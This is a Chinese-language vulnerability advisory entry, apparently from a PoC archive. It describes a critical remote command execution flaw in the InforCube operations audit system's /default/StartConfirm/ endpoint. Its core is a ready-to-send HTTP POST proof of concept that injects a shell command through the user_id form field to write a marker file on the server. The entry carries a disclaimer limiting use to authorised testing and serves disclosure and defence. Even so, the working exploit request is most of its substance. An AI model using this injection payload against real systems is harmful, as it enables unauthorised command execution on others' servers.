---
title: InforCube运维管理审计系统 StartConfirm 远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: InforCube
published: '2024-12-16 18:28:40'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b5f72bb1-9ec3-45cc-859a-00ab97ce695a
biupoc_url: https://poc.biu.life/ti/mTrZ10evlQZWHOrug76pZfsycxRy2z_jZVs5ppAqYX6tmn7QSoTyW-jeloVOBjhfujijbQCgikjoTf5_jNDIID48vuOJ2KP8PAC0cdFTJfXgXKhRtHzLBQye0Li2-EnwpTo
references:
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://cn.t00ls.com/articles-74097.html
- https://www.gm7.org/archives/32778
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# InforCube运维管理审计系统 StartConfirm 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mTrZ10evlQZWHOrug76pZfsycxRy2z_jZVs5ppAqYX6tmn7QSoTyW-jeloVOBjhfujijbQCgikjoTf5_jNDIID48vuOJ2KP8PAC0cdFTJfXgXKhRtHzLBQye0Li2-EnwpTo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：InforCube
- **收录日期**：2024-12-16 18:28:40
- **PoC 状态**：Public

## 描述

远程命令执行漏洞是指攻击者通过构造特定的请求，使得服务器端执行非预期的命令，从而可能导致未授权的数据访问、权限提升、服务中断等严重后果。这种漏洞通常由于应用程序对用户输入的验证不充分或者对外部命令调用缺乏必要的安全控制而产生。

## PoC

```http
POST /default/StartConfirm/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 118
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

username=1&user_id=;echo 57a0f6cd8679d6182e31d871a9779f00>vspnarxf.txt;&google_key_dec=1&safety_code1=1&safety_code2=1
```

独立文件：[`pocs/2024/2024_inforcube运维管理审计系统-startconfirm-远程命令执行漏洞.http`](../../pocs/2024/2024_inforcube运维管理审计系统-startconfirm-远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b5f72bb1-9ec3-45cc-859a-00ab97ce695a
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://cn.t00ls.com/articles-74097.html
- https://www.gm7.org/archives/32778
- https://zhuanlan.zhihu.com/p/1932214870562047555
